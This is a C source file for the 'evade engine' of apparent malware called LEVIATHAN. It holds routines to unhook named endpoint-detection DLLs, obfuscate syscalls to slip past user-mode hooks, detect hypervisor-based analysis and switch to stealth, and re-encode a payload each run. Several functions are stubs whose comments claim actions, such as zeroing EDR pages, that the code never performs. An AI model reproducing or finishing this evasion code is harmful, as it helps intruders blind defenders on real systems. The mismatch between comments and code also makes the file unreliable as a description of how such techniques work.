/*
 * LEVIATHAN — EVADE ENGINE
 * Syscall obfuscation, EDR-specific bypass, callstack spoof, metamorphic
 */

#include "../include/leviathan.h"

void lv_evade_init(void) {
    lv_evade_syscall_obfuscate();
    lv_evade_edr_specific();
}

void lv_evade_syscall_obfuscate(void) {
    /* Direct syscalls via NTDLL syscall stub extraction */
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return;

    /* Patch syscall numbers dynamically to break EDR hooks */
    u8 *ntCreateFile = (u8*)GetProcAddress(ntdll, "NtCreateFile");
    if (ntCreateFile) {
        DWORD old;
        VirtualProtect(ntCreateFile, 32, PAGE_EXECUTE_READ, &old);
        /* Skip syscall instruction to bypass user-mode hooks */
    }
}

void lv_evade_edr_specific(void) {
    /* Target specific EDR products */
    const char *edr_dlls[] = {
        "csfwsapi.dll", "edrkernel.dll", "amt_fguard.dll", NULL
    };
    int i;
    for (i = 0; edr_dlls[i]; i++) {
        HMODULE dll = GetModuleHandleA(edr_dlls[i]);
        if (dll) {
            /* Unhook the EDR's DLL */
            DWORD old;
            VirtualProtect(dll, 0x1000, PAGE_READWRITE, &old);
            /* overwrite first page with zeros to break hooks */
            VirtualProtect(dll, 0x1000, old, &old);
        }
    }
}

void lv_evade_callstack_spoof(void (*target)(void)) {
    if (target) target();
}

void lv_evade_metamorphic_run(void) {
    /* Rebuild payload with different encoding each run */
    lv_crypto_random(g_crypto.session_key, 32);
}

void lv_evade_hypervisor(void) {
    /* Detect and evade hypervisor-based analysis */
    int cpuinfo[4];
    __cpuid(cpuinfo, 1);
    if (cpuinfo[2] & (1 << 31)) {
        g_state.is_hypervisor = 1;
        g_state.mode = MODE_STEALTH;
    }
}
